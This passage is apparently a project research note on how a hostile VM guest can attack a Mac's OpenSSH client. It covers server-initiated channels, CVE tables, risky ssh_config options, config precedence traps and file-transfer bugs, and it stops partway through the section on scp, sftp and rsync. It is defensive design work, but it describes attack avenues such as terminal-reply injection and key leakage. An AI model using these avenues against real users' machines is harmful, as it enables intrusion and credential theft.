# The SSH client against a hostile guest

Date: 2026-12-19. Research for milestone 4 (`~/.ssh/config.d/fenice`, `fenice proxy`, `fenice doctor`), milestone 5 (`fenice code`) and milestone 11 (`fenice cp`). Grounded in `THREAT_MODEL.md` sections 2 and 9, `PLAN.md` section 2 (must-have 8), decision 13 and section 5, ADR 0020, and the research note `coding-env-and-code-server.md` (not yet in the repository). No Go code in `main` writes an SSH config yet: `grep -rnF ProxyCommand --include=*.go` finds no SSH config code outside `_vendor`.

## Question

The guest is hostile: root in the guest controls `sshd`, so it controls every byte the SSH server sends. That includes protocol messages, the host key, the banner, keyboard-interactive prompts, channel-open requests, global requests, the exit status, scp and sftp replies, and all terminal output. How can such a guest attack the Mac through the SSH client session, and which settings and design choices limit that?

## How each claim is known

- **[source]** Read in OpenSSH portable at tag `V_10_6_P2` (`clientloop.c`, `ssh.c`, `sshconnect.c`, `sshconnect2.c`, `readconf.c`, `channels.c`, `cipher.c`, `kex.c`, `utf8.c` from https://github.com/openssh/openssh-portable), Apple's OpenSSH source (https://github.com/apple-oss-distributions/OpenSSH), tmux `master` (`input.c`, `options-table.c` from https://github.com/tmux/tmux), Ghostty (`src/config/Config.zig`), iTerm2 (`iTermAdvancedSettingsModel.m`) and Chromium (`net/cookies/cookie_util.cc`).
- **[docs]** OpenSSH release notes (https://www.openssh.org/releasenotes.html and https://www.openssh.org/txt/release-X.Y), ssh_config(5) at https://man.openbsd.org/ssh_config.5, ssh(1), scp(1), openrsync(1) and sandbox-exec(1) man pages on this Mac, CVE records from the CVE.org API (https://cveawg.mitre.org/api/cve/CVE-ID), Qualys advisories, Apple security notes, Ghostty config reference and GitHub security advisories, iTerm2 documentation and changelogs, Rex documentation and changelog, RFC 6265, Chrome developer docs.
- **[local]** Run on this Mac (macOS 27.2.1): `ssh -V`, `ssh -G` on test config files in a scratch directory, `strings` on app binaries, and `sandbox-exec` runs. No connection was made to any host.
- **[judgement]** My assessment. Marked where it matters.

What I could not verify is listed in section 10. The work that follows from this note is in GitHub issues, listed in section 11.3.

## Verification (2026-12-19)

Three independent fact checks read this note against the OpenSSH 10.6p2 source, the CVE records, the release notes, the vendor docs and the repository, and reran every `ssh -G` and `sandbox-exec` test on this Mac. They found no wrong CVE numbers or fix versions. They found wrong claims about how ssh behaves (`StrictHostKeyChecking accept-new` and changed keys, the shell that runs `ProxyCommand`, `Compression no`, ssh and `$HOME`), quotes from the wrong page (Chrome), out-of-date facts (iTerm2 versions, Rex, the state of `THREAT_MODEL.md` and ADR 0020), wrong repository references, and test designs that could not fail. Those are fixed in this version, and the missing risks they found are added. Still not verified: everything in section 10, mainly Rex's defaults for title reports and Kitty graphics files, whether Apple backported the OpenSSH 10.6 sftp fix, and anything about a real browser (no browser was run).

## Short answer

1. **The SSH protocol gives the server little power over the client.** A server can open only four kinds of channels toward the client, and the client refuses each one unless the user asked for it [source]. The real dangers are (a) options that hand power to the server (agent forwarding, remote forwards, X11), (b) memory bugs in the client, which still appear (2016, and twice in 2026), (c) files the client writes from server data (scp, sftp, rsync), and (d) the terminal, which runs whatever escape sequences the guest prints.
2. **The config file is the weak point, not the options.** In ssh_config the first value wins, so a `Host *` block above the fenice block silently overrides it. Some options add up instead (`IdentityFile`, `CertificateFile`, `SendEnv`, and the forwards), so a user's `Host *` can offer the user's main key to the guest. `ssh -A` on the command line beats `ForwardAgent no` in any file [local]. The fix is `IdentityAgent none`, a fenice-owned file that fenice's own commands use with `ssh -F`, and a `fenice doctor` check for plain `ssh` (#298, #471).
3. **The terminal is the largest remaining risk.** Ghostty allows OSC 52 clipboard writes by default, and Rex allows them while the pane has focus [docs]. A report query (such as the title report) is worse than it looks: the guest can send the query as its last bytes and close the session, and the terminal's answer is then typed into the Mac shell that ran `ssh` (https://dgl.cx/2023/09/ansi-terminal-security, "Reverse SSH shell"). Nothing checks the terminal today (#472, #473).
4. **code-server in the Mac's browser is guest code with a loopback address.** Chrome does not ask permission when a loopback page sends requests to other loopback ports, so a guest page can send requests to every service on the Mac's `127.0.0.1` [docs]. This is input for the code-server design (#300).

## 1. What a hostile server can send to the client

This section lists the protocol paths a server can use after the key exchange. Each one is in `clientloop.c` at `V_10_6_P2` unless another file is named [source].

| Server action | What the client does | Code |
|---|---|---|
| Open an `auth-agent@openssh.com` channel | Refused unless `ForwardAgent` is on. The client prints "Warning: ssh server tried agent forwarding." and "this is probably a break-in attempt by a malicious server." | `client_request_agent`, `clientloop.c:1840` |
| Open an `x11` channel | Refused unless `ForwardX11` is on (or after `ForwardX11Timeout`), with a matching warning: "Warning: ssh server tried X11 forwarding." | `client_request_x11`, `clientloop.c:1802` |
| Open a `forwarded-tcpip` channel | Connected only to a listen address and port the client asked for with `-R` or `RemoteForward` (`channels.c:4894-4918`). A `RemoteForward` with a port and no destination makes the client a SOCKS proxy, and then the server picks the destination ("allows a remote client to connect to arbitrary destinations from the local machine", ssh_config(5)) | `clientloop.c:1720` |
| Open a `forwarded-streamlocal@openssh.com` channel | Connected only to a socket path the client asked for (`channel_connect_by_listen_path`, `clientloop.c:1795`) | `clientloop.c:1780` |
| Any other channel type | Refused with `SSH2_OPEN_ADMINISTRATIVELY_PROHIBITED` | `client_input_channel_open`, `clientloop.c:1923`, refusal at 1969 |
| Global request `hostkeys-00@openssh.com` | Adds new host keys and removes keys the server no longer lists ("Deprecating obsolete hostkey", `clientloop.c:2296`), if `UpdateHostKeys` allows it. The server must prove it holds each new key (`hostkeys-prove`, 2400) | `client_input_hostkeys`, `clientloop.c:2468` |
| Banner and keyboard-interactive name, instruction and prompts | Printed through `fmprintf`, which escapes ESC and other control characters with `vis(3)` (`utf8.c:195`). Newline, carriage return and tab pass (`utf8.c:144-146`), and so does every printable Unicode character in a UTF-8 locale (151-176). So a banner can overwrite the start of a line or use look-alike characters, and the words are still the guest's words | `sshconnect2.c:580-581`, `sshconnect2.c:2102`, `utf8.c` |
| Session output (stdout and stderr of the shell) | Written to the terminal unchanged | |
| `exit-status` | Becomes ssh's own exit code | `clientloop.c:2008-2020` |
| Compression offer | With `Compression no` the client still proposes `none,zlib@openssh.com` (`cipher.c:133-137`), and the first client name the server also lists wins (`kex.c:879-888`). A server that lists only `zlib@openssh.com` turns compression on. No ssh_config option removes zlib from the proposal | `cipher.c`, `kex.c` |

So, with forwarding off, the guest's protocol power comes down to four things: memory bugs in the client's parsers (including zlib inflate, which the guest can always reach), what it writes into files (host keys, scp and sftp), what it prints to the terminal, and the exit code and output of fenice's own ssh calls. Code that runs ssh must treat the exit code and the output as guest data, not as proof that a command worked (#298, #183).

The guest also learns the exact client version: ssh sends `SSH-2.0-OpenSSH_10.6p2` (`kex.c:1296`) and its algorithm lists. That tells a guest which client bug to try.

Example of the warning, from the code above. If a fake server opens an agent channel against a client with `ForwardAgent no`, and the client has opened a session, ssh prints:

```
Warning: ssh server tried agent forwarding.
Warning: this is probably a break-in attempt by a malicious server.
```

A test should assert first that the test agent saw no connection, and only then on this text (#470).

## 2. OpenSSH client bugs reachable from a server

"Server to client" means a hostile server can trigger it without help from the network. "On-path" means it needs a machine in the middle. In fenice the guest is the endpoint, not a machine in the middle, and the path is inside `feniced`'s TLS (ADR 0020).

| Bug | What | Who can trigger it | Fixed in | Matters for fenice |
|---|---|---|---|---|
| CVE-2016-0777 | Roaming: the server reads client memory, "as demonstrated by reading a private key" | Server to client | 7.1p2 | Shows the class: a hostile server reading client keys. https://www.qualys.com/2016/01/14/cve-2016-0777-cve-2016-0778/openssh-cve-2016-0777-cve-2016-0778.txt |
| CVE-2016-0778 | Roaming: heap-based buffer overflow, only "when certain proxy and forward options are enabled" | Server to client | 7.1p2 | Same advisory |
| CVE-2018-20685 | scp: filename `.` or empty changes the permissions of the target directory | Server to client | 8.0 | Legacy scp only. https://sintonen.fi/advisories/scp-client-multiple-vulnerabilities.txt |
| CVE-2019-6111 | scp: "the server chooses which files/directories are sent", so it can overwrite files in the target directory, with `-r` also subdirectories such as `.ssh/authorized_keys` | Server to client | 8.0 (checks names, "not readily fixed") | Legacy scp only. https://www.openssh.org/txt/release-8.0 |
| CVE-2019-6109, CVE-2019-6110 | scp: server names and stderr with ANSI codes hide extra files from the user | Server to client | 8.0 for 6109; the advisory lists no OpenSSH patch for 6110 | Output spoofing |
| CVE-2020-12062 | scp `-rp`: overwrite files in the download directory. The vendor says it "can achieve no more than a hostile peer is already able to achieve within the scp protocol" | Server to client | 8.3 | Legacy scp only. https://www.openssh.org/txt/release-8.3 |
| CVE-2020-14145 | Algorithm negotiation leaks whether the client already knows a host key | On-path, first connection only | Partly mitigated in 8.4 (the release notes do not name the CVE; the record lists 8.4 as still affected) | No: the key is pinned before first boot, and the guest is the endpoint |
| CVE-2023-38408 | ssh-agent PKCS#11: "remote code execution if an agent is forwarded to an attacker-controlled system" | Server to client, needs agent forwarding | 9.3p2 | Yes if agent forwarding were ever on. https://www.qualys.com/2023/07/19/cve-2023-38408/rce-openssh-forwarded-ssh-agent.txt |
| CVE-2023-48795 (Terrapin) | Drops packets at the start of the encrypted stream | On-path | 9.6 (strict key exchange) | Low: the path is inside TLS. https://terrapin-attack.com/ |
| CVE-2023-51385 | Shell metacharacters in a user or host name reach a `%`-token in `ProxyCommand` or `Match exec` | Whoever supplies the name | 9.6 | Yes for fenice's `ProxyCommand` if VM names were not checked (#469) |
| CVE-2024-39894 | ObscureKeystrokeTiming did not work | Network observer | 9.8 | The Host and `feniced` see SSH packet timing |
| CVE-2025-26465 | With `VerifyHostKeyDNS` set to `yes` or `ask`, an on-path attacker can pose as any server | On-path | 9.9p2 | No if `VerifyHostKeyDNS no` (the default). https://www.qualys.com/2025/02/18/openssh-mitm-dos.txt |
| CVE-2025-26466 | "The OpenSSH client and server are vulnerable to a pre-authentication denial-of-service attack" (memory and CPU, through `SSH2_MSG_PING`) | Server to client | 9.9p2 (affected 9.5p1 to 9.9p1) | Denial of service only. Same Qualys advisory |
| CVE-2025-61984, CVE-2025-61985 | Control characters in user names, or `\0` in an `ssh://` URI, give code execution "when a ProxyCommand is used" | Whoever supplies the name | 10.1 | Yes, fenice uses `ProxyCommand` |
| (no CVE) 10.3 | Metacharacter check on command-line user names "was performed too late" for `Match exec` with `%u`; `-J` and `-oProxyJump` name checks; mux confirmation not checked for `ssh -O proxy`; scp in legacy (`-O`) mode, downloading as root without `-p`, did not clear setuid and setgid bits | Local input; the scp item is server to client | 10.3 | Names, and one more reason never to pass `-O`. https://www.openssh.org/txt/release-10.3 |
| (no CVE) 10.4 | sftp: "a malicious server could cause the file to be downloaded to an unexpected location"; scp remote-to-remote writes to the parent directory (the victim is the other remote, not the Mac); ssh: "client-side use-after-free if the server changes its host key during a key reexchange"; a peer could keep sending non-key-exchange messages during rekey, "causing memory to be wasted" | **Server to client** | 10.4 | Yes. https://www.openssh.org/txt/release-10.4 |
| (no CVE) 10.5 | ssh: use-after-free when a remote forward is added through the mux socket (local mux user, only with ControlMaster). ssh-agent: operations "intended to be limited to local use only could be performed remotely, including the ability to add PKCS#11 tokens", through a forwarded agent while the agent is locked | Mux half: local. Agent half: a remote host with a forwarded agent | 10.5 | Only with ControlMaster or agent forwarding. https://www.openssh.org/txt/release-10.5 |
| (no CVE) 10.6 | sftp: "a server could return paths that could manipulate a recursive copy operation into writing outside its target directory"; compressed payloads no longer inflate past the maximum packet length; LZ77 compression side channel across channels; `$` and `\` refused in command-line user names | **Server to client** (sftp, inflate) | 10.6 | Yes. https://www.openssh.org/txt/release-10.6 |
| CVE-2026-132473 | Apple: "A path handling issue ... A remote attacker may be able to cause arbitrary code execution" in OpenSSH | Apple does not say client or server | macOS 27.3 (2026-12-14) | Update the Mac. https://support.apple.com/en-us/150143 |

CVE descriptions are quoted from the CVE.org records. Fixed versions without a link come from https://www.openssh.org/releasenotes.html, except the 8.0 fix for CVE-2018-20685 and CVE-2019-6109: release 8.0 names only CVE-2019-6111, so that version comes from the fix commits listed in the sintonen advisory (first in tag `V_8_0_P1`). OpenSSH 10.6p2 (2026-11-05) is the newest release today; it fixes only a server-side bug (a password authentication bypass in `sshd`), so it does not change the client picture.

**What this Mac runs [local]:**

```
$ /usr/bin/ssh -V
OpenSSH_10.5p1, LibreSSL 3.3.6          # Apple, macOS 27.2.1
$ ssh -V
OpenSSH_10.6p2, OpenSSL 4.1.0 23 Oct 2026   # Homebrew, /opt/homebrew/bin/ssh, first on PATH
```

Apple's 10.5p1 is older than the 10.6 sftp fix. I could not find out whether Apple backported it; the fix adds no new strings, so `strings /usr/bin/sftp` cannot tell. macOS 27.3 (released 2026-12-14) fixes CVE-2026-132473 in OpenSSH and CVE-2026-132453 in rsync ("A remote attacker may be able to overwrite existing files", fixed "with improved validation of symlinks"), https://support.apple.com/en-us/150143. This Mac is on 27.2.1.

**Lesson [judgement]:** server-to-client bugs in the client and in sftp were fixed in 2016, 2019, and twice in 2026 (10.4 and 10.6). Expect more. Settings cannot stop a memory bug in the parser; only a current version (a floor checked by `fenice doctor`, #471) and containment (section 7) help.

## 3. Options that give the server power, and the safe value

"Guest power" means what a hostile guest can do when the option has the unsafe value. Quotes are from ssh_config(5), https://man.openbsd.org/ssh_config.5.

| Option | Guest power with the unsafe value | Safe value for a VM |
|---|---|---|
| `ForwardAgent` | Uses every key in the Mac's agent while you are connected ("they can perform operations on the keys that enable them to authenticate", ssh(1)). Also the route for CVE-2023-38408 and the 10.5 agent bug | `no`, and also `IdentityAgent none` (below) |
| `IdentityAgent` | With an agent, `ssh -A` on the command line still forwards it. `none` makes ssh unset `SSH_AUTH_SOCK` (`ssh.c:1651`), and then the forward is dropped in `check_agent_present` (`ssh.c:2159-2169`), so there is no agent to forward or to offer keys from | `none` |
| `AddKeysToAgent` | Puts the VM key into the agent, where another forwarded session could use it | `no` |
| `IdentitiesOnly`, `IdentityFile` | Without `IdentitiesOnly`, every agent key is offered. The guest learns each public key, and a public key often names you (for example through `https://github.com/<user>.keys`). The guest can also answer "this key is OK" to make the client sign, which for a FIDO key means a touch prompt the user did not expect. The signature is bound to that session, so it cannot be used elsewhere | `IdentitiesOnly yes` and only fenice's key. See section 4: `IdentityFile` adds up across blocks |
| `PKCS11Provider` | A provider from a `Host *` block offers smart card keys to the guest | `none` |
| `GSSAPIAuthentication`, `GSSAPIDelegateCredentials`, `HostbasedAuthentication` | The server lists the methods to try. Delegation hands Kerberos credentials to the guest | All default to `no`. `PreferredAuthentications publickey` keeps the client from trying them |
| `ForwardX11`, `ForwardX11Trusted` | With trusted X11, "remote X11 clients will have full access to the original X11 display" (keystrokes, screenshots). macOS has no X server unless XQuartz is installed | `ForwardX11 no` |
| `RemoteForward` / `-R` | The guest connects to the named Mac address and port. With no destination, the client becomes a SOCKS proxy and the guest picks any destination the Mac can reach (`channels.c:4908-4910`). `PermitRemoteOpen` limits that | None. `ClearAllForwardings yes` in the VM block |
| `LocalForward` / `-L` | The guest cannot add a `-L`, but it controls what answers on the Mac's local port. Any Mac process can connect to that port | Only the one `fenice code` opens on purpose, on `127.0.0.1`, with `ExitOnForwardFailure yes`. `ClearAllForwardings yes` also drops command-line `-L`, so `fenice code` passes `-o ClearAllForwardings=no` (section 8) |
| `GatewayPorts` | `yes` binds local forwards on all addresses, so the LAN reaches the guest through the Mac. An explicit bind address on `-L` beats it | `no` (default), and always name `127.0.0.1` in `-L` |
| `Tunnel` | Layer 2 or 3 tunnel device between Mac and guest | `no` (default) |
| `PermitLocalCommand`, `LocalCommand` | Runs a command on the Mac after connecting. Its tokens are client values plus `%T` (`ssh.c:2262-2268`), not guest values, so the guest cannot inject into it. The risk is a `LocalCommand` in a `Host *` block running for VMs | `PermitLocalCommand no` |
| `KnownHostsCommand` | A command from a `Host *` block runs on the Mac for every VM connection, with the server's host key (`%K`), its fingerprint (`%f`) and key type (`%t`) as tokens | `none` |
| `ProxyCommand` tokens | `%h`, `%r`, `%n` are expanded, and the line is run by the user's shell: `$SHELL -c`, zsh by default on macOS, `/bin/sh` only when `SHELL` is unset (`sshconnect.c:233-234`). The same holds for `Match exec` and `LocalCommand`. Which characters are dangerous depends on that shell. The values come from the user's command line, not the guest. CVE-2023-51385, CVE-2025-61984 and the 10.3 and 10.6 items show that names with metacharacters lead to injection | A literal command with a literal VM name, as in ADR 0020: `ProxyCommand /opt/homebrew/bin/fenice proxy fowl 22` (the real path of the fenice binary). VM names checked by one strict rule (#469) |
| `SendEnv` | Sends Mac environment variables to the guest. Apple's `/usr/bin/ssh` reads `/etc/ssh/ssh_config`, which has `SendEnv LANG LC_*`, so the guest learns your locale. Homebrew ssh reads `/opt/homebrew/etc/ssh/ssh_config` instead, which has no `SendEnv` on this Mac [local]. A user line such as `SendEnv GITHUB_TOKEN` would send the token | None set in the VM block. `SendEnv -*` in the VM block cannot clear the system file's line, because the system file is read after the user file |
| `SetEnv` | Sends fixed `NAME=VALUE` pairs written in the config, not Mac variables. It is first-match-wins (`readconf.c:1962-1984`), so a block above can set it | None set. A `Host *` `SetEnv` reaches VMs; `fenice doctor` reports it (#471) |
| `UpdateHostKeys` | The guest may add host keys to the known_hosts file and remove ones it no longer lists ("only accepted if the key used to authenticate the host was already trusted"). The guest already has the trusted key, so this mostly lets it write into a Mac file that fenice should own. 10.4 fixed a client use-after-free on host key change during rekey | `no`. The default is already off when `UserKnownHostsFile` is set (`readconf.c:2950-2957`), but an earlier `Host *` with `UpdateHostKeys yes` wins |
| `StrictHostKeyChecking` | With `ask`, an unknown key becomes a prompt; with `accept-new`, an unknown key is added without asking; with `no` or `off`, even a changed key is accepted. A changed key is refused with `yes`, `ask` and `accept-new`. So the risk is the case where the pinned file is missing or does not hold the key | `yes`, with the key pinned before first boot |
| `NoHostAuthenticationForProxyCommand` (Apple's ssh only) | Not in the man page. With `yes`, every host reached through a `ProxyCommand` skips the host key check ("Forcing accepting of host key for ProxyCommand", Apple's `sshconnect.c:1170-1175`). Every VM uses a `ProxyCommand`, so a `Host *` line with it turns off the pinned key for plain `ssh fowl` | Cannot be set in the shared file: Homebrew ssh fails on it with "Bad configuration option". fenice's own calls use `-F`, and `fenice doctor` checks `/usr/bin/ssh -G` (#471) |
| `UserKnownHostsFile`, `GlobalKnownHostsFile` | A shared file mixes VM keys with real hosts' keys | A fenice-owned file (`~/.ssh/fenice_known_hosts`, #298), `GlobalKnownHostsFile none`. `none` works for the global file in both binaries (`ssh.c:1516-1523`) but the man page documents it only for the user file |
| `HostKeyAlgorithms` | No direct guest power. The guest has one Ed25519 host key (`guest/rootfs/debian/customize.sh`) | `ssh-ed25519` |
| `HashKnownHosts` | No effect against the guest. It hides names from someone who reads the file on the Mac | Not needed for a fenice-owned file |
| `VerifyHostKeyDNS` | CVE-2025-26465 | `no` (default) |
| `CanonicalizeHostname` | DNS can rewrite the name. With `yes` and a `ProxyCommand` the name never reaches DNS, but with `always` "canonicalization is applied to proxied connections too" | `no` (default) |
| `Match exec` | Runs a command while parsing config. ssh_config(5) online: "exec should not be used in the global /etc/ssh/ssh_config to control security-sensitive configuration such as EnableSSHKeysign." (not in the 10.6p2 man page) | Not used by fenice |
| `ControlMaster`, `ControlPersist` | A master connection stays open after you close the terminal (`ControlPersist 10m` keeps it 10 minutes), and new sessions and `ssh -O forward` reuse it without a new key exchange or new options. 10.3 and 10.5 fixed mux bugs. scp and sftp pass `ControlMaster no` since 10.0, but they still use a master that already exists | `ControlMaster no`, `ControlPath none` |
| `EnableEscapeCommandline`, `EscapeChar` | `~C` could add port forwards at runtime (release 9.2). It is off by default since 9.2. Escapes are read from stdin and work only with a tty (`ssh.c:2349-2350`). A terminal reply to a guest query also lands on stdin (section 6), so a reply could carry an escape. The escapes left (`~.`, `~R`, `~^Z`, `~&`, `~B`, `~V`, `~v`, `~I`, `~#`) close, rekey, suspend or show information; none gives the guest access to the Mac | `EnableEscapeCommandline no` (default) |
| `KbdInteractiveAuthentication`, `PasswordAuthentication` | The guest writes the prompt text. It can ask "Mac login password:" or "Enter your 1Password master password:" | `no`, `no`, `PreferredAuthentications publickey` |
| Banner and `LogLevel` | The guest writes the banner, and it is printed at `LogLevel INFO` (`sshconnect2.c:580`). Control characters are escaped, but the words can lie. A `Host *` `LogLevel QUIET` would also hide the "tried agent forwarding" warning | `LogLevel INFO`. `ERROR` hides banners but also hides useful messages |
| `ObscureKeystrokeTiming` | No effect against the guest, which sees every keystroke in plaintext. It hides typing rhythm from the Host and `feniced`, which see SSH packets. Two limits: chaff is sent only if the server advertises `ping@openssh.com` (`clientloop.c:517`), so a hostile guest can turn it off silently, and it is "automatically disabled when any non-interactive session is active (e.g. sftp, X11 or port forwarding)" | `yes` (default, "20ms packet interval") |
| `Compression` | `no` is only a preference: the guest can still turn on zlib (section 1), so the client's inflate code is reachable from the guest (10.6 fixed "compressed payloads don't inflate past the maximum supported packet length"). 10.6 also disabled the LZ77 dictionary shared across channels | `no` (default), but it is not a control |
| `RequestTTY` | No security effect. `-T` only stops the pty request on the server. ssh still writes the guest's bytes to its stdout unchanged, so if stdout is a terminal, escape sequences still run | `auto` for people. fenice's own calls capture ssh's stdout and stderr through a pipe and never pass them to the terminal (#298) |
| `ServerAliveInterval` | No security effect. Closes dead sessions | Optional |
| `ProxyUseFdpass` | Not a guest risk; see section 9 | `no` (default) |
| `WarnWeakCrypto` | Warns on a non post-quantum key exchange (10.1) | `yes` (default) |
| `RefuseConnection` | 10.1: refuses a connection with a message when a block matches. Useful to make plain `ssh <vm-ip>` fail | Optional |

## 4. The config file traps

These facts decide whether the options in section 3 actually apply. Each was checked with `ssh -G` on a test file, with both `/usr/bin/ssh` and Homebrew `ssh` [local], unless marked otherwise.

**Trap 1: the first value wins.** ssh_config(5): "Unless noted otherwise, for each configuration directive, the first specified value will be used." A common `~/.ssh/config` has a `Host *` block with `ControlMaster auto` and `UpdateHostKeys yes`. If fenice's block comes after it, the `Host *` values win:

```
# test file "bad": Host * first, then Host fowl
$ ssh -F bad -G fowl | grep -E '^(controlmaster|updatehostkeys|forwardagent) '
controlmaster auto
updatehostkeys true
forwardagent yes

# test file "good": Host fowl first, then the same Host *
$ ssh -F good -G fowl | grep -E '^(controlmaster|updatehostkeys|forwardagent) '
controlmaster false
updatehostkeys false
forwardagent no
```

With the wrong order, a `Host *` `ProxyJump` even removes fenice's `ProxyCommand`: `-G` shows `proxyjump bastion` and no `proxycommand` line. So `Include ~/.ssh/config.d/fenice` must be the first line of `~/.ssh/config` that is not a comment. A bare option above the Include also wins. An `Include` inside a `Host` block only applies to that block (`readconf.c:2146-2150` restores the Host state after an Include).

**Trap 2: some options add up instead.** `IdentityFile`, `CertificateFile`, `LocalForward`, `RemoteForward`, `DynamicForward` and `SendEnv` collect values from every matching block. With fenice's block first:

```
# test file "acc": Host fowl (IdentitiesOnly yes, IdentityFile .../fowl, SendEnv -*)
#                  then Host * (IdentityFile ~/.ssh/id_main, CertificateFile ~/.ssh/id_main-cert.pub,
#                               RemoteForward 9000 ..., SendEnv LANG LC_*)
$ ssh -F acc -G fowl | grep -E '^(identityfile|certificatefile|remoteforward|sendenv) '
remoteforward 9000 [127.0.0.1]:22
identityfile ~/.config/fenice/keys/fowl
identityfile ~/.ssh/id_main
certificatefile ~/.ssh/id_main-cert.pub
sendenv LANG
sendenv LC_*
```

`IdentitiesOnly yes` limits keys to the listed files, but the `Host *` file is listed too, so the user's main key is offered to the guest. An `IdentityFile none` line does not help: `ssh.c:2403-2408` skips only that one entry. `ClearAllForwardings yes` does clear the forwards, including those from `Host *`. So after the fenice block, a `Host *` can still add only `IdentityFile`, `CertificateFile` and `SendEnv` (tested with a hostile `Host *` after the block of section 11.1).

**Trap 3: the command line beats every file.**

```
$ ssh -F good -A -G fowl | grep '^forwardagent '
forwardagent yes
```

`IdentityAgent none` makes `-A` harmless, because then no agent socket exists for ssh to forward. But the command line also beats `IdentityAgent none`: `ssh -A -o IdentityAgent=SSH_AUTH_SOCK -G fowl` prints `identityagent SSH_AUTH_SOCK` and `forwardagent yes`. `ClearAllForwardings yes` drops `-L`, `-R` and `-D` from the command line, but `-X`, `-Y`, `-M -S`, `-J` and `-w` still win (tested: `-Y` gives `forwardx11 yes`). Read in the source, not run: `ForwardAgent <socket path>` together with `-N` still reaches the agent socket, because the forward is cleared only in `ssh_session2_setup` (`ssh.c:2198`) and `clientloop.c:1851-1854` connects to the path. This needs a command-line option or a wrong Include order.

**Trap 4: ssh ignores `$HOME`.** ssh reads `~/.ssh/config` from the passwd entry (`ssh.c:581`, `pw->pw_dir`). `HOME=<fake> ssh -G fowl` still reads the real config, on both binaries. A test that puts a bad config in a temporary `HOME` reads the developer's real config instead. Tests must pass the user config with `-F`.

**Trap 5: two ssh binaries, two system configs.** Apple's `/usr/bin/ssh` reads `/etc/ssh/ssh_config` and `/etc/ssh/ssh_known_hosts`. Homebrew ssh reads `/opt/homebrew/etc/ssh/ssh_config` and `/opt/homebrew/etc/ssh/ssh_known_hosts` (from `strings /opt/homebrew/bin/ssh`). Apple's ssh also has `NoHostAuthenticationForProxyCommand` (section 3), which Homebrew's rejects. Every `ssh -G` check must run the same binary the user runs, and an option that one binary does not know breaks ssh for every host, because the Include line makes every ssh run parse the file.

**Trap 6: `-F` has no permission check.** With `-F`, ssh does not check the file's owner and mode (`SSHCONF_CHECKPERM` is not set). fenice must write the file with mode 0600 and check it.

**Trap 7: plain `ssh` fails open.** If the fenice block or the Include line is missing, `ssh fowl` falls back to DNS and the user's defaults with no error. With `-F`, a missing file is a fatal error, which is good.

**What follows [judgement]:** a block in `~/.ssh/config.d/fenice` is good for plain `ssh fowl`, but fenice cannot make it safe alone, because the user's other blocks still add keys and the command line beats it. Two fixes work together:

1. fenice's own `ssh` calls (`fenice code`, token delivery, `claude auth status`, `fenice exec`, `fenice cp`) run `ssh -F ~/.ssh/config.d/fenice`. With `-F`, ssh reads only that file: not `~/.ssh/config` and not the system file (`ssh.c:572-590`). One Go function builds these arguments (#298).
2. `fenice doctor` compares `ssh -G <vm>` with `ssh -F ~/.ssh/config.d/fenice -G <vm>` for each VM and each ssh binary, and reports every line that differs (#471).

The research note `coding-env-and-code-server.md` plans `ssh -F /dev/null` for provisioning. That also skips the user's config, but then the pinned known_hosts file and `StrictHostKeyChecking yes` must be passed with `-o`, or ssh falls back to `~/.ssh/known_hosts` and `StrictHostKeyChecking ask` (with `BatchMode=yes`, `ask` fails instead of prompting). #298 now uses `-F ~/.ssh/config.d/fenice` instead, which avoids that mistake and also keeps Apple's `NoHostAuthenticationForProxyCommand` from a user's `Host *` out of fenice's calls.

Still open: which ssh binary fenice itself runs. #298 checks the file with each binary after each write; the CLI should pick one binary for its own calls, and `fenice doctor` must check that one.

## 5. File transfer: scp, sftp, rsync

**Legacy scp trusts the server's names.** In the rcp protocol "the server chooses which files/directories are sent" (CVE-2019-6111). OpenSSH 8.0 added name checks but said "The scp protocol is outdated, inflexible and not readily fixed" (https://www.openssh.org/txt/release-8.0). OpenSSH 9.0 "switches scp(1) from using the legacy scp/rcp protocol to using the SFTP protocol by default" (https://www.openssh.org/txt/release-9.0). The `-O` flag brings the old protocol back (scp(1) on this Mac), and 10.3 fixed one more `-O` bug (setuid bits not cleared). Never pass `-O`.

**sftp is better but not safe.** 10.4 and 10.6 fixed two sftp client bugs where a hostile server wrote outside the target directory. Both are server-to-client. The 10.6 fix is in `sftp-client.c` (`sftp_lsreaddir`), which scp in SFTP mode also uses for recursive copies. So `scp -r` from a VM with Apple's `/usr/bin/scp` (10.5p1) is exposed unless Apple backported the fix. 10.4 also fixed an scp bug for copies between two remote hosts, where the victim is the other remote host.

**rsync on macOS is openrsync.** `/usr/bin/rsync` on this Mac prints "openrsync: protocol version 29 / rsync version 2.6.9 compatible", and its man page is OPENRSYNC(1) [local]. The CERT note for the January 2025 rsync bugs (https://kb.cert.org/vuls/id/952657) lists two that a malicious server triggers against a client: CVE-2024-12086 (the server reads client files byte by byte through checksums, when the client uploads) and CVE-2024-12087 (path traversal through `--inc-recursive`, "can be enabled by the server even if not explicitly enabled by the client"). CVE-2024-12088 is a `--safe-links` bypass in the client. These are samba rsync bugs in "versions 3.3.0 and below", fixed in 3.4.0. Samba rsync negotiates inc-recursive only for protocol 30 and later (`compat.c`), and openrsync says it is "compatible with rsync protocol versions 27 - 29", so openrsync likely does not have that code path [judgement, not verified]. But Apple fixed its own rsync symlink bug, CVE-2026-132453, in macOS 27.3. So openrsync is not free of server-to-client bugs either. Samba rsync had many more fixes in 2026 (3.4.2 on 2026-04-28 to 3.5.2 on 2026-11-04), several on the receiving side, for example CVE-2026-53785 ("the receiver's implied-parent creation ... placed the new directories and file outside the destination tree") and CVE-2026-70458 (an out-of-bounds write in the receiver), https://github.com/RsyncProject/rsync/blob/master/NEWS.md. That matters if a Homebrew rsync is ever used; only `/usr/bin/rsync` is installed now.

**Files from a guest carry no quarantine flag.** Ghostty's advisory GHSA-mfw9-xcr3-7gfp makes this point for an app bundle in a cloned Git repository: such files "may not carry a quarantine attribute and so may not be assessed by Gatekeeper". The same holds for scp, sftp and rsync, because the terminal apps do not opt in to file quarantine: Rex, Ghostty, iTerm2 and Terminal.app have no `LSFileQuarantineEnabled` key in their `Info.plist`, and a file made by a command in a test carried only `com.apple.provenance` [local]. A pulled `.app` or `.command` file can later be opened by a click (section 6).

**Rules [judgement]:**

- Code leaves a VM through `git push` to GitHub, not through file copies to the Mac. Copies from a VM to the Mac should be rare.
